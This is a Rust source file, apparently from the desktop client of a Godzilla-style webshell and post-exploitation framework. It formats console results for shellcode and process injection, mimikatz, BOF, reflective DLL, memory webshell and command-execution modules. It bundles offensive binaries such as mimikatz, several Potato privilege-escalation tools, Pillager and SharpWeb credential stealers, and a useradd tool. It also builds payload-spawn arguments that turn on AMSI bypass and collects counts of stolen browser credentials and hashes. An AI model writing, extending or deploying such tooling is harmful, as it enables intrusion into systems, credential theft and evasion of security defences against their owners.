pub fn format_coderunner_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] coderunner 执行成功\n"
    } else {
        "[!] coderunner 执行失败\n"
    });
    for key in ["language", "className", "exitCode"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    let output = console_output_text(value);
    if let Some(text) = &output {
        console_block(&mut out, "[output]", text);
    }
    if let Some(result) = jval_str(value, "result") {
        let same = output
            .as_deref()
            .map(|t| t.trim() == result.trim())
            .unwrap_or(false);
        if !same {
            console_block(&mut out, "[result]", &result);
        }
    }
    console_finish(out)
}

pub fn format_portscan_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] portscan · scan 完成\n"
    } else {
        "[!] portscan · scan 失败\n"
    });
    if let Some(hosts) = value.get("hosts").and_then(Value::as_array) {
        let list: Vec<String> = hosts.iter().map(value_console_text).collect();
        if !list.is_empty() {
            out.push_str(&format!("    hosts: {}\n", list.join(", ")));
        }
    }
    for key in ["portCount", "probes", "openCount"] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(results) = value.get("results").and_then(Value::as_array) {
        if !results.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[open] ({})\n", results.len()));
            for r in results {
                let host = r.get("host").and_then(Value::as_str).unwrap_or("");
                let port = r.get("port").map(value_console_text).unwrap_or_default();
                let latency = r
                    .get("latencyMs")
                    .map(value_console_text)
                    .unwrap_or_default();
                let banner = r.get("banner").and_then(Value::as_str).unwrap_or("");
                if banner.is_empty() {
                    out.push_str(&format!("  {host}:{port}  ({latency} ms)\n"));
                } else {
                    out.push_str(&format!(
                        "  {host}:{port}  ({latency} ms)  banner: {}\n",
                        banner.replace(['\r', '\n'], " ")
                    ));
                }
            }
        }
    }
    console_finish(out)
}

pub fn format_zip_console(value: &Value) -> String {
    let ok = jbool(value, "success").unwrap_or(false);
    let mut out = String::new();
    out.push_str(if ok {
        "[+] zip 执行成功\n"
    } else {
        "[!] zip 执行失败\n"
    });
    for key in ["archive", "archivePath", "destPath", "extracted", "entries"] {
        if value.get(key).map(|v| v.is_array()).unwrap_or(false) {
            continue;
        }
        console_kv(&mut out, value, key);
    }
    if let Some(entries) = value.get("entries").and_then(Value::as_array) {
        if !entries.is_empty() {
            if !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&format!("\n[entries] ({})\n", entries.len()));
            for e in entries {
                let name = e.get("name").and_then(Value::as_str).unwrap_or("");
                let size = e
                    .get("size")
                    .map(value_console_text)
                    .unwrap_or_else(|| "0".to_string());
                out.push_str(&format!("  {size:>10}  {name}\n"));
            }
        }
    }
    if let Some(err) = console_error(value) {
        console_block(&mut out, "[error]", &err);
    }
    console_finish(out)
}

/// Convert a module result JSON object into readable console text (Godzilla-style `console result`).
pub fn format_console_result(kind: &str, value: &Value) -> String {
    match kind {
        "shellcode" | "shellcode_loader" | "jna" | "process_inject" => {
            format_shellcode_console(value)
        }
        "mimikatz" => format_mimikatz_console(value),
        "bof" | "bof_x64" | "bof_x86" => format_bof_console(value),
        "reflective_dll" | "reflective_dll_x64" | "reflective_dll_x86" => {
            format_reflective_console(value)
        }
        "memoryspider" => format_memoryspider_console(value),
        "memshell" => format_memshell_console(value),
        "info" => format_info_console(value),
        "screen" | "screenshot" => format_screen_console(value),
        "classloader" | "class_loader" | "nclassloader" | "jarloader" | "jar_loader" => {
            format_classloader_console(value)
        }
        "jvm_process" => format_jvm_process_console(value),
        "avscan" | "av_scan" => format_avscan_console(value),
        "coderunner" | "code_runner" => format_coderunner_console(value),
        "portscan" | "port_scan" => format_portscan_console(value),
        "zip" => format_zip_console(value),
        "tokenmanager" | "token_manager" => format_tokenmanager_console(value),
        "cmdexec" | "cmd_exec" => format_cmdexec_console(value),
        _ => format_generic_console(value),
    }
}

// ---------------------------------------------------------------------------
// cpui helpers for post-exploitation panels
// ---------------------------------------------------------------------------

pub(crate) fn format_bytes(bytes: u64) -> String {
    const UNITS: [&str; 5] = ["B", "KB", "MB", "GB", "TB"];
    let mut value = bytes as f64;
    let mut unit = 0usize;
    while value >= 1024.0 && unit < UNITS.len() - 1 {
        value /= 1024.0;
        unit += 1;
    }
    if unit == 0 {
        format!("{bytes} B")
    } else {
        format!("{value:.1} {}", UNITS[unit])
    }
}

pub(crate) fn form_label(ui: &mut Ui<'_>, palette: &Palette, text: &str) {
    ui.text(text)
        .text_sm()
        .text_color(palette.text_muted);
}

pub(crate) fn form_input(
    ui: &mut Ui<'_>,
    value: &mut String,
    width: f32,
    hint: &str,
) -> cpui::Response {
    ui.text_input(value)
        .mono()
        .small()
        .w(width)
        .placeholder(hint)
        .response()
}

pub(crate) fn plugin_form_strip(
    ui: &mut Ui<'_>,
    palette: &Palette,
    add_contents: impl FnOnce(&mut Ui<'_>),
) {
    ui.column()
        .w_fill()
        .bg(palette.bg_surface)
        .px(10)
        .py(8)
        .gap(6)
        .children(add_contents);
    components::hline(ui, palette);
}

pub(crate) fn dropped_file_path(ui: &Ui<'_>) -> Option<String> {
    ui.dropped_files()
        .first()
        .map(|p| p.display().to_string())
}

/// Cached header/size badge for a local payload file.
pub(crate) fn cached_file_badge(_ui: &Ui<'_>, path: &str) -> Option<(String, BadgeTone)> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return None;
    }
    let meta = std::fs::metadata(trimmed).ok()?;
    if !meta.is_file() {
        return None;
    }
    let mut sample = [0u8; 1024];
    let read = std::fs::File::open(trimmed)
        .and_then(|mut f| std::io::Read::read(&mut f, &mut sample))
        .unwrap_or(0);
    let kind = detect_shellcode_input_kind(&sample[..read]);
    let label = match kind {
        "dotnet" => format!(".NET · {}", format_bytes(meta.len())),
        "pe" => format!(
            "{} · {}",
            inspect_pe_header(&sample[..read]),
            format_bytes(meta.len())
        ),
        _ => format!("RAW · {}", format_bytes(meta.len())),
    };
    let tone = if kind == "raw" {
        BadgeTone::Neutral
    } else {
        BadgeTone::Accent
    };
    Some((label, tone))
}

fn console_status(console: &str, raw: &str) -> Option<(BadgeTone, &'static str)> {
    if raw.trim().is_empty() && console.trim().is_empty() {
        return None;
    }
    let first = console.lines().next().unwrap_or("");
    if first.starts_with("[!]") {
        Some((BadgeTone::Danger, "失败"))
    } else {
        Some((BadgeTone::Success, "成功"))
    }
}

pub(crate) fn console_line_color(line: &str, palette: &Palette) -> cpui::Color {
    if line.starts_with("[+]") {
        palette.success
    } else if line.starts_with("[!]") {
        palette.danger
    } else if line.starts_with('[') {
        palette.accent
    } else if line.starts_with("    ") || line.starts_with("  ") {
        palette.text_muted
    } else {
        palette.code_fg
    }
}

pub(crate) fn render_title_bar(
    ui: &mut Ui<'_>,
    palette: &Palette,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    right: impl FnOnce(&mut Ui<'_>),
) {
    ui.row()
        .w_fill()
        .items_center()
        .bg(palette.bg_surface)
        .px(10)
        .py(4)
        .gap(6)
        .children(|ui| {
            ui.text(title)
                .text_sm()
                .font_semibold()
                .text_color(palette.text_primary);
            if let Some((text, tone)) = badge {
                components::status_badge(ui, text, tone);
            }
            ui.spacer();
            right(ui);
        });
}

/// Godzilla-style `console result` pane: readable console text by default, raw JSON on toggle.
#[allow(clippy::too_many_arguments)]
pub(crate) fn render_console_pane(
    ui: &mut Ui<'_>,
    palette: &Palette,
    state: &mut DesktopAppState,
    id_salt: &str,
    loading: bool,
    task_id: Option<&str>,
    elapsed_ms: Option<u64>,
    extra_meta: Option<&str>,
    height: f32,
    console: &mut String,
    raw: &mut String,
    show_raw: &mut bool,
    error: &mut Option<String>,
) {
    if let Some(err) = error.clone() {
        let mut close = false;
        ui.row()
            .w_fill()
            .items_center()
            .gap(8)
            .px(10)
            .py(4)
            .bg(palette.danger_soft)
            .children(|ui| {
                ui.text(err.as_str()).text_sm().text_color(palette.danger);
                ui.spacer();
                if ui.button("关闭").outline().small().clicked() {
                    close = true;
                }
            });
        if close {
            *error = None;
        }
        ui.column().w_fill().h(4);
    }
    let box_h = height.max(160.0);
    ui.column()
        .w_fill()
        .bg(palette.code_bg)
        .border(1.0, palette.border)
        .rounded(2.0)
        .gap(0)
        .children(|ui| {
            let mut do_clear = false;
            let mut do_copy = false;
            let mut do_toggle_raw = false;
            let mut do_fmt = false;
            let mut do_tasks = false;
            let header_badge = if loading {
                None
            } else {
                console_status(console, raw)
            };
            ui.row()
                .w_fill()
                .items_center()
                .bg(palette.bg_surface)
                .px(10)
                .py(4)
                .gap(6)
                .children(|ui| {
                    ui.text("console result")
                        .text_sm()
                        .font_semibold()
                        .text_color(palette.text_primary);
                    if loading {
                        ui.spinner().size(12);
                        ui.text("执行中...")
                            .text_sm()
                            .text_color(palette.text_muted);
                    } else if let Some((tone, label)) = header_badge {
                        components::status_badge(ui, label, tone);
                    }
                    if let Some(ms) = elapsed_ms {
                        ui.text(format!("{ms} ms"))
                            .mono()
                            .text_sm()
                            .text_color(palette.text_muted);
                    }
                    if let Some(meta) = extra_meta.filter(|m| !m.trim().is_empty()) {
                        ui.text(meta)
                            .text_sm()
                            .text_color(palette.text_muted)
                            .truncate()
                            .w(240.0);
                    }
                    if let Some(tid) = task_id {
                        let short_chars: String = tid.chars().take(10).collect();
                        if ui
                            .button(format!("查看任务 ({short_chars})"))
                            .outline()
                            .small()
                            .tooltip(tid)
                            .clicked()
                        {
                            do_tasks = true;
                        }
                    }
                    ui.spacer();
                    if !console.is_empty() || !raw.is_empty() {
                        if ui.button("清空").outline().small().clicked() {
                            do_clear = true;
                        }
                        if ui.button("复制").outline().small().clicked() {
                            do_copy = true;
                        }
                        if !raw.is_empty() {
                            if ui
                                .button(if *show_raw {
                                    "控制台"
                                } else {
                                    "原始 JSON"
                                })
                                .outline()
                                .small()
                                .clicked()
                            {
                                do_toggle_raw = true;
                            }
                        }
                    }
                    if *show_raw && !raw.is_empty() && ui.button("格式化 JSON").outline().small().clicked() {
                        do_fmt = true;
                    }
                });
            components::hline(ui, palette);
            ui.column()
                .w_fill()
                .h((box_h - 36.0).max(48.0))
                .bg(palette.code_bg)
                .px(10)
                .py(8)
                .children(|ui| {
                    if *show_raw && !raw.is_empty() {
                        code_editor::render(
                            ui,
                            palette,
                            &format!("{id_salt}_raw"),
                            raw,
                            CodeLang::Json,
                            true,
                            true,
                            true,
                            "",
                        );
                    } else if !console.trim().is_empty() {
                        ui.scroll()
                            .fill()
                            .both_axes()
                            .children(|ui| {
                                ui.column().w_fill().gap(0).children(|ui| {
                                    for line in console.split('\n') {
                                        let color = console_line_color(line, palette);
                                        ui.text(line)
                                            .mono()
                                            .text_sm()
                                            .text_color(color)
                                            .selectable();
                                    }
                                });
                            });
                    } else {
                        ui.column().fill().center().gap(6).children(|ui| {
                            if loading {
                                ui.spinner();
                                ui.text("正在执行请求，等待返回...")
                                    .text_sm()
                                    .text_color(palette.text_muted);
                            } else {
                                ui.text("等待执行，结果将在此显示")
                                    .text_sm()
                                    .text_color(palette.text_muted);
                            }
                        });
                    }
                });
            if do_clear {
                console.clear();
                raw.clear();
                *show_raw = false;
            }
            if do_copy {
                let text = if *show_raw && !raw.is_empty() {
                    raw.as_str()
                } else {
                    console.as_str()
                };
                if !text.is_empty() {
                    ui.copy_text(text);
                    state.toast_info("结果已复制到剪贴板");
                }
            }
            if do_toggle_raw {
                *show_raw = !*show_raw;
            }
            if do_fmt && format_json_value_in_place(raw, error) {
                state.toast_info("结果 JSON 已格式化");
            }
            if do_tasks {
                state.emit_event(UiEvent::OpenTasksDrawer {
                    tab: TasksDrawerTab::Tasks,
                });
            }
        });
}

fn payload_text_badge(text: &str) -> Option<(String, BadgeTone)> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return None;
    }
    if looks_like_shellcode_hex(trimmed) {
        return Some(("Hex".to_string(), BadgeTone::Success));
    }
    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    let prefix: String = compact.chars().take(2048).collect();
    let decode_len = prefix.len() - (prefix.len() % 4);
    if decode_len == 0 {
        return Some(("Base64".to_string(), BadgeTone::Accent));
    }
    match base64::engine::general_purpose::STANDARD.decode(&prefix.as_bytes()[..decode_len]) {
        Ok(bytes) => {
            let kind = detect_shellcode_input_kind(&bytes[..bytes.len().min(1024)]);
            let label = match kind {
                "pe" => "Base64 · PE",
                "dotnet" => "Base64 · .NET",
                _ => "Base64",
            };
            Some((label.to_string(), BadgeTone::Accent))
        }
        Err(_) => Some(("格式未知".to_string(), BadgeTone::Warning)),
    }
}

#[allow(clippy::too_many_arguments)]
pub(crate) fn render_code_editor_panel(
    ui: &mut Ui<'_>,
    palette: &Palette,
    id_salt: &str,
    title: &str,
    badge: Option<(&str, BadgeTone)>,
    height: f32,
    text: &mut String,
    hint: &str,
    lang: CodeLang,
    right: impl FnOnce(&mut Ui<'_>),
) {
    let box_h = height.max(96.0);
    ui.column()
        .w_fill()
        .bg(palette.code_bg)
        .border(1.0, palette.border)
        .rounded(2.0)
        .gap(0)
        .children(|ui| {
            render_title_bar(ui, palette, title, badge, right);
            components::hline(ui, palette);
            ui.column()
                .w_fill()
                .h((box_h - 36.0).max(48.0))
                .bg(palette.code_bg)
                .children(|ui| {
                    code_editor::render(ui, palette, id_salt, text, lang, true, false, true, hint);
                });
        });
}

fn render_native_runtime_warning_strip(
    ui: &mut Ui<'_>,
    palette: &Palette,
    runtime: Option<RuntimeKind>,
) {
    let Some(rt) = runtime else {
        return;
    };
    if !matches!(rt, RuntimeKind::Java | RuntimeKind::Php | RuntimeKind::NodeJs) {
        return;
    }
    ui.row()
        .w_fill()
        .bg(palette.bg_elevated)
        .px(10)
        .py(4)
        .gap(4)
        .children(|ui| {
            ui.text("提示：")
                .text_sm()
                .font_semibold()
                .text_color(palette.warning);
            ui.text(format!(
                "当前目标运行时为 {rt}，该原生后渗透模块通常仅适用于 Windows / Native 目标"
            ))
            .text_sm()
            .text_color(palette.text_primary);
        });
    components::hline(ui, palette);
}

pub mod bof;
pub mod memory_spider;
pub mod memshell;
pub mod mimikatz;
pub mod netrecon;
pub mod potato;
pub mod reflective;
pub mod shellcode;
pub mod useradd;

pub mod runtime_tools;

// Shared embedded post-exploitation payloads used by multiple tool panels.
const POTATO_WRAPPER_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/WsPotato.exe");
const MIMIKATZ64_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/mimikatz-64.exe");
const WS_MIMIKATZ_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/WsMimikatz.exe");
const PILLAGER_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/Pillager.exe");
const HUNTER_BYTES: &[u8] = include_bytes!("../../../../../../../assets/payloads/postex/hunter.exe");
const SHARPWEB_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/SharpWeb.dll");
const SHARPWEB_HOST_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/runtime/csharp/out/WsSharpWeb.exe");
const PRINTNOTIFY_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/PrintNotifyPotato.dll");
const SWEETPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/SweetPotato.dll");
const GODPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/GodPotato.dll");
const SIGMAPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/SigmaPotato.dll");
const DEADPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/DeadPotato.dll");
const EFS_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/SharpEfsPotato.dll");
const SPOOLER_RPRN_BYTES: &[u8] =
    include_bytes!("../../../../../../../assets/payloads/postex/GslnRprn.dll");
const USERADD_BYTES: &[u8] = include_bytes!("../../../../../../../assets/payloads/postex/useradd.exe");

fn spawn_assembly_args(
    assembly: &[u8],
    command_line: &str,
    host: &str,
    wait_ms: u32,
    terminate: bool,
) -> Value {
    let host = if host.trim().is_empty() {
        DEFAULT_SHELLCODE_SPAWN_FILE
    } else {
        host.trim()
    };
    json!({
        "assemblyBase64": base64::engine::general_purpose::STANDARD.encode(assembly),
        "commandLine": command_line,
        "is64": true,
        "bypassAmsi": true,
        "bypassEtw": false,
        "type": "spawn",
        "excuteFile": host,
        "readWaitTime": wait_ms.min(MAX_SHELLCODE_WAIT_MS),
        "terminate": terminate,
    })
}

fn spawn_pe_args(pe: &[u8], host_line: &str, wait_ms: u32, terminate: bool) -> Value {
    json!({
        "peBase64": base64::engine::general_purpose::STANDARD.encode(pe),
        "type": "spawn",
        "excuteFile": host_line.trim(),
        "readWaitTime": wait_ms.min(MAX_SHELLCODE_WAIT_MS),
        "terminate": terminate,
    })
}

/// Console formatter for tools run through shellcode spawn (.NET assembly or PE→shellcode).
fn format_spawn_tool_console(label: &str, value: &Value) -> String {
    let ok = jbool(value, "success")
        .or_else(|| jbool(value, "ok"))
        .unwrap_or(false);
    let mut out = String::new();
    if ok {
        out.push_str(&format!("[+] {label} 执行成功\n"));
    } else {
        out.push_str(&format!("[!] {label} 执行失败\n"));
    }
    for key in [
        "excuteFile",
        "readWaitTime",
        "shellcodeSize",
        "hostSize",
        "dllSize",
        "convertedFrom",
        "chromiumCredentialCount",
        "firefoxCredentialCount",
        "credentialCount",
        "hashCount",
    ] {
        console_kv(&mut out, value, key);
    }
    let err = console_error(value);
    if let Some(err) = &err {
        console_block(&mut out, "[error]", err);
    }
    if let Some(msg) = jval_str(value, "message") {
        if err.as_deref() != Some(msg.as_str()) {
            console_block(&mut out, "[message]", &msg);
        }
    }
    if let Some(conv) = jval_str(value, "convertLog") {
        if !conv.trim().is_empty() {
            console_block(&mut out, "[convertLog]", &conv);
        }
    }
    if let Some(log) = jval_str(value, "log") {
        if !log.trim().is_empty() {
            console_block(&mut out, "[log]", &log);
        }
    }
    console_hashes(&mut out, value);
    if let Some(text) = console_output_text(value) {
        let cleaned = text
            .strip_prefix("ok\n")
            .or_else(|| text.strip_prefix("ok\r\n"))
            .unwrap_or(&text);
        if !cleaned.trim().is_empty() {
            console_block(&mut out, "[output]", cleaned);
        } else if ok {
            console_block(&mut out, "[output]", "(无回显输出)");
        }
    } else if ok {
        console_block(&mut out, "[output]", "(无回显输出)");
    }
    console_finish(out)
}

pub use bof::render_bof;
pub use memory_spider::render_memory_spider;
pub use memshell::render_memshell_injector;
pub use mimikatz::render_mimikatz;
pub use netrecon::render_netrecon;
pub use potato::render_potato;
pub use reflective::render_reflective_dll;
pub use runtime_tools::{render_csharp, render_java, render_jvm_process};
pub use shellcode::{
    build_shellcode_args, build_shellcode_launch_args, detect_shellcode_input_kind,
    format_json_value_in_place, looks_like_shellcode_hex, render_shellcode,
    ShellcodeConvertOptions, DEFAULT_SHELLCODE_SPAWN_FILE, MAX_SHELLCODE_WAIT_MS,
};
pub use useradd::render_useradd;

/// Extract the fully-qualified class name from raw Java `.class` bytes.

pub(crate) fn class_name_from_class_bytes(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 10 || !bytes.starts_with(&[0xCA, 0xFE, 0xBA, 0xBE]) {
        return None;
    }
    let cp_u2 = |pos: &mut usize| -> Option<u16> {
        let end = pos.checked_add(2)?;
        if end > bytes.len() {
            return None;
        }
        let v = u16::from_be_bytes([bytes[*pos], bytes[*pos + 1]]);
        *pos = end;
        Some(v)
    };
    let mut pos = 8usize;
    let cp_count = cp_u2(&mut pos)? as usize;
    if cp_count == 0 {
        return None;
    }
    let mut utf8: Vec<Option<String>> = vec![None; cp_count];
    let mut class_names: Vec<u16> = vec![0; cp_count];
    let mut i = 1usize;
    while i < cp_count {
        let tag = *bytes.get(pos)?;
        pos += 1;
        match tag {
            1 => {
                let len = cp_u2(&mut pos)? as usize;
                let end = pos.checked_add(len)?;
                if end > bytes.len() {
                    return None;
                }
                let text = String::from_utf8_lossy(&bytes[pos..end]).to_string();
                utf8[i] = Some(text);
                pos = end;
            }
            3 | 4 => {
                pos = pos.checked_add(4)?;
            }
            5 | 6 => {
                pos = pos.checked_add(8)?;
                i += 1;
            }
            7 => {
                class_names[i] = cp_u2(&mut pos)?;
            }
            8 | 16 | 19 | 20 => {
                pos = pos.checked_add(2)?;
            }
            9 | 10 | 11 | 12 | 17 | 18 => {
                pos = pos.checked_add(4)?;
            }
            15 => {
                pos = pos.checked_add(3)?;
            }
            _ => return None,
        }
        if pos > bytes.len() {
            return None;
        }
        i += 1;
    }
    let _access = cp_u2(&mut pos)?;
    let this_class = cp_u2(&mut pos)? as usize;
    let name_idx = *class_names.get(this_class)? as usize;
    let name = utf8.get(name_idx)?.clone()?;
    Some(name.replace('/', "."))
}
